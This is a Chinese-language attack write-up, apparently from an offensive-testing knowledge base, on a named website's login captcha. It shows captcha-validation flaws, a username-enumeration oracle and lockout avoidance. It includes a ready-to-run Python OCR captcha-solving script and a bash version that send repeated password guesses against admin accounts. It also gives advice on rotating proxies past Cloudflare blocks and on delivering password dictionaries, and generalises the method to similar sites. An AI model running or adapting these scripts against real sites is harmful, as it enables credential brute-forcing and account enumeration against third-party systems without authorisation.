# bghz.cc 图形码 /api/captcha 校验逻辑缺陷（大小写/首尾空白容错、无账号绑定、用户名不存在跳过校验）

## 结论

服务端 `POST /api/auth/login` 的图形码校验是「弱等值比较 + 分支内校验」：

1. **大小写不敏感**：比对前统一转大小写，OCR 出小写、提交大写同样通过。
2. **忽略首尾空白/换行**：`"  5q95  "`、`"YPHm\n"` 都通过，tesseract 的 `\f`/换行尾巴可以直接带上去。
3. **与账号 / IP / session 无绑定**：任意一张新解出的码可以打任意用户名（在 admin 通道解出的码直接打 user001、10086 均通过）。
4. **一码一用**：成功消费一次后再用同一 captchaId+code 重放被拒；也不做前缀/包含匹配（`7qqh7qqh` 被拒）。
5. **校验只发生在「用户名已存在」分支**：用户名不存在时，`captchaId:"deadbeefdeadbeef"` + `captchaCode:"zzzzzz"` 也直接进入口令校验，返回「账号或密码错误」。这条把登录接口本身变成零成本用户名存在性 oracle。
6. **428 是逐请求的「缺码挑战」**：请求里没带有效图形码时回 428；每次请求都附一张新解出的码时，同一账号连续 14 次错误口令全部回「账号或密码错误」，零 428、零账号级计数。图形码防线只剩「每请求一次 OCR」的成本。

## 前置条件

- 一条能打到真后端的 HTTPS 通道：直连源站 IP + `SNI/Host=www.bghz.cc`，或可用代理出口（CONNECT）。本机直连常被 Cloudflare 403，出口被封就换一条。
- ddddocr（`pip install ddddocr`）或 tesseract（含 leptonica，`--psm 8` + 字符白名单）。
- 不需要任何账号、不需要 Cookie、不需要登录态。
- 判据：
  - 应答 `账号或密码错误` → 图形码已被接受，进入口令校验。
  - 应答 `验证码错误或已过期` → 图形码被拒（错码 / 复用 / 已消费）。
  - 应答 428 → 本次请求未携带有效图形码。

## 步骤 1：通道自证（排除黑洞出口）

```http
GET /api/health HTTP/1.1
Host: www.bghz.cc
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Origin: https://www.bghz.cc
Referer: https://www.bghz.cc/
Connection: close
```

期望：

```json
{"code":200,"msg":"ok","data":{"db":"up","redis":"up","uptime":28698}}
```

约 70B 且含 `"db":"up"` 才算真后端。回 48B 空包 / 502 / 无 body → 出口落到黑洞或错误节点，换通道。

## 步骤 2：取一张一次性图形码

```http
GET /api/captcha HTTP/1.1
Host: www.bghz.cc
Accept: application/json, text/plain, */*
Origin: https://www.bghz.cc
Referer: https://www.bghz.cc/
```

```json
{"code":200,"msg":"success","data":{"captchaId":"<32位hex>","img":"data:image/png;base64,iVBORw0KGgo..."}}
```

base64 解码后为 240×80 RGB PNG。`captchaId` 一次性，每次提交前重新取。

## 步骤 3：提交并判读

```http
POST /api/auth/login HTTP/1.1
Host: www.bghz.cc
Content-Type: application/json
Origin: https://www.bghz.cc
Referer: https://www.bghz.cc/

{"userName":"admin","password":"zzq_ex0","captchaId":"<步骤2的captchaId>","captchaCode":"<OCR结果>"}
```

结果映射：

| 应答 | 含义 |
|---|---|
| `{"code":400,"msg":"账号或密码错误"}` | 图形码通过，口令错误 |
| `{"code":400,"msg":"验证码错误或已过期"}` | 图形码没过（OCR 错 / 码已消费 / captchaId 过期） |
| `{"code":428,...}` | 本请求未带有效图形码（逐请求挑战，不是账号锁） |

## 步骤 4：六组验证（可原样复跑）

| 组 | 输入 | 结果 | 证明 |
|---|---|---|---|
| [1] 大小写 | Enut→ENUT、Ej98→EJ98、V8w9→V8W9、9Ept→9Ept | 4/4 「账号或密码错误」 | 大小写不敏感 |
| [2] 首尾空白 | `"  5q95  "`（码 5q95）、`"YPHm\n"`（码 YPHm） | 各 3/3 「账号或密码错误」 | 首尾空白/换行被 trim |
| [3] 非前缀 + 一次性 | 码 7qqh 提交 `7qqh7qqh`；已消费的同一 captchaId+code 重放 | 各 3/3 「验证码错误或已过期」 | 不做前缀匹配、一码一用 |
| [4] 不绑账号 | 新码直接打 user001 / 10086 | 3/3 「账号或密码错误」 | 码与用户名无绑定 |
| [5] 不存在用户名跳过 | 随机名 + `captchaId:"deadbeefdeadbeef"` + `captchaCode:"zzzzzz"` | 2/2 「账号或密码错误」 | 校验只在存在分支执行 |
| [6] 428 语义 | admin 连续 14 次错口令，每次附新码（exact 3 + UPPER 3 + lower 2 + 前后空格 3 + 末尾换行 3） | 14/14 「账号或密码错误」、零 428；同账号完全不带 captcha 单发 → 428 | 428 = 缺码挑战，非账号锁 |

[5] 的 oracle 用法：同一发请求里，`不存在用户名 + 假 captchaId + 乱码 code` 回「账号或密码错误」；`存在用户名 + 假 captchaId + 乱码 code` 回「验证码错误或已过期」。批量前先用已知存在的 admin/user001/10086 各打一发做对照校准，两分支都复现后再灌候选名。

## 步骤 5：复现脚本

```python
#!/usr/bin/env python3
# bghz_captcha_logic_probe.py  [proxy]   例: python3 bghz_captcha_logic_probe.py http://45.189.57.114:3129
import base64, io, json, os, random, string, subprocess, sys, time
import requests
from urllib3 import disable_warnings
disable_warnings()

BASE = "https://www.bghz.cc"
PROXY = sys.argv[1] if len(sys.argv) > 1 else ""
S = requests.Session(); S.verify = False
if PROXY:
    S.proxies = {"http": PROXY, "https": PROXY}
H = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Accept": "application/json, text/plain, */*",
    "Origin": BASE, "Referer": BASE + "/",
}

# ---------- OCR ----------
try:
    import ddddocr
    _ocr = ddddocr.DdddOcr(show_ad=False)
    def ocr(png): return _ocr.classification(png)
except Exception:
    import tempfile
    def ocr(png):
        p = tempfile.mktemp(suffix=".png"); open(p, "wb").write(png)
        out = subprocess.run(["tesseract", p, "stdout", "--psm", "8", "-c",
            "tessedit_char_whitelist=0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"],
            capture_output=True, text=True).stdout
        os.unlink(p)
        return out.strip().replace(" ", "").replace("\f", "")

def health():
    r = S.get(BASE + "/api/health", headers=H, timeout=25)
    return r.status_code, r.text[:200]

def new_cap():
    d = S.get(BASE + "/api/captcha", headers=H, timeout=25).json()["data"]
    png = base64.b64decode(d["img"].split(",", 1)[1])
    return d["captchaId"], ocr(png), png

def login(user, pw, cid=None, code=None, timeout=25):
    body = {"userName": user, "password": pw}
    if cid is not None:
        body["captchaId"] = cid
        body["captchaCode"] = code
    r = S.post(BASE + "/api/auth/login", headers=H, json=body, timeout=timeout)
    try: return r.status_code, r.json()
    except Exception: return r.status_code, {"raw": r.text[:300]}

# ---------- 单点验证：拿到「账号或密码错误」即证明码被接受 ----------
def prove_accept(user, pw, transform, tries=6):
    for _ in range(tries):
        cid, code, _ = new_cap()
        if not code: continue
        sc, j = login(user, pw, cid, transform(code))
        msg = j.get("msg", "")
        if msg == "账号或密码错误":
            return True, code, j
        time.sleep(0.6)
    return False, None, None

if __name__ == "__main__":
    print("health:", health())
    # [1] 大小写
    print("[1] upper:", prove_accept("admin", "zzq_ex0", lambda s: s.upper()))
    # [2] 首尾空白 / 换行
    print("[2] pad  :", prove_accept("admin", "zzq_ex0", lambda s: "  " + s + "  "))
    print("[2] nl   :", prove_accept("admin", "zzq_ex0", lambda s: s + "\n"))
    # [3] 非前缀 + 一次性重放
    cid, code, _ = new_cap()
    print("[3] dup  :", login("admin", "zzq_ex0", cid, code + code))
    # [4] 不绑账号
    print("[4] user1:", prove_accept("user001", "zzq_ex0", lambda s: s))
    # [5] 不存在用户名跳过校验
    for i in range(2):
        u = "zzqnc" + "".join(random.choices(string.ascii_lowercase, k=8))
        print("[5]", u, login(u, "zzqnope", "deadbeefdeadbeef", "zzzzzz"))
    # [6] 428 对照：完全不带 captcha
    print("[6] no-cap:", login("admin", "zzq_wrong_A1"))
    # [6] 连续带新码错口令
    ok = 0
    for i in range(14):
        cid, code, _ = new_cap()
        if not code: continue
        sc, j = login("admin", "zzq_wrong_%d" % i, cid, code)
        if j.get("msg") == "账号或密码错误": ok += 1
        else: print("  非 400:", j)
        time.sleep(0.5)
    print("[6] 14 连错 -> 账号或密码错误 命中数:", ok)
```

bash 等价（单发手动版）：

```bash
BASE=https://www.bghz.cc
PX=${PX:-}          # 直连留空；代理填 http://ip:port
if [ -n "$PX" ]; then CURL="curl -sk -x $PX"; else CURL="curl -sk --noproxy '*'"; fi
$CURL $BASE/api/health; echo
R=$($CURL $BASE/api/captcha)
CID=$(printf '%s' "$R" | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["captchaId"])')
printf '%s' "$R" | python3 -c 'import sys,json,base64;d=json.load(sys.stdin)["data"];open("cap.png","wb").write(base64.b64decode(d["img"].split(",",1)[1]))'
CODE=$(tesseract cap.png stdout --psm 8 -c tessedit_char_whitelist=0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ | tr -d ' \f\n' | tr 'a-z' 'A-Z')
$CURL -H 'Content-Type: application/json' -H "Origin: $BASE" -H "Referer: $BASE/" \
  -d "{\"userName\":\"admin\",\"password\":\"zzq_ex0\",\"captchaId\":\"$CID\",\"captchaCode\":\"$CODE\"}" \
  $BASE/api/auth/login; echo
```

## 步骤 6：失败原因对照

| 现象 | 原因 | 处置 |
|---|---|---|
| 403 + Cloudflare `Sorry, you have been blocked` | 本机出口被 CF 拦 | 换代理出口（CONNECT），固定 SNI=Host=www.bghz.cc |
| 404 `接口不存在` / 503 空包 / 48B 空 body | 出口落到黑洞或不同节点 | 冷却 30–60s 换出口，先重跑 `/api/health` |
| 连续「验证码错误或已过期」 | OCR 错，或同一 captchaId 复用了 | 一码一用；PNG 放大 3 倍再 OCR；ddddocr 与 tesseract 双跑取一致结果 |
| 带码仍回 428 | captchaId 已过期，或码里带了 trim 不覆盖的内嵌空格 | 重取新码；只保留 `[A-Za-z0-9]` |
| `7qqh7qqh` 类前缀提交通过 | 判据写错（服务端是完整等值比较） | 以「账号或密码错误」为唯一通过判据 |

## 可复用结论

- 打这一类「图形码 + 登录锁」站点，先测三件事：大小写、首尾空白、用户名不存在时的校验顺序。三者任一有缺陷，OCR 的容错空间和打点节奏都会明显变宽。
- OCR 输出直接 `strip()` 并统一大小写再提交，省掉一轮重试。
- 口令字典投递时每发取新码，账号级 428 计数不累积；真正的封顶只在 nginx per-IP 令牌桶（burst≈6、1/5s）。
- 登录接口本身可当用户名存在性 oracle：不存在用户名无需真码，成本为 0；存在用户名要一张真码才能把「验证码错误」和「口令错误」区分开。

## 与库内条目的关系

- id=660：图形码 OCR 可识别 + 有效码请求不触发账号锁（finding 210）。本条补的是校验实现细节：大小写/空白容错、无绑定、一次性、跳过不存在分支，并给出登录端点用户名 oracle。
- id=644：注册接口用户名存在性 oracle + 逐请求滑块绕过 428。本条是登录接口侧的 oracle 与 428 语义澄清。
- id=650：不带码 6 次错口令触发 428 的锁定 DoS。本条是其反面：带新码的请求 14 发零 428。
- id=643：滑块图像差分自动通过，用于 428 出现后取 token。本条走图形码，不走滑块。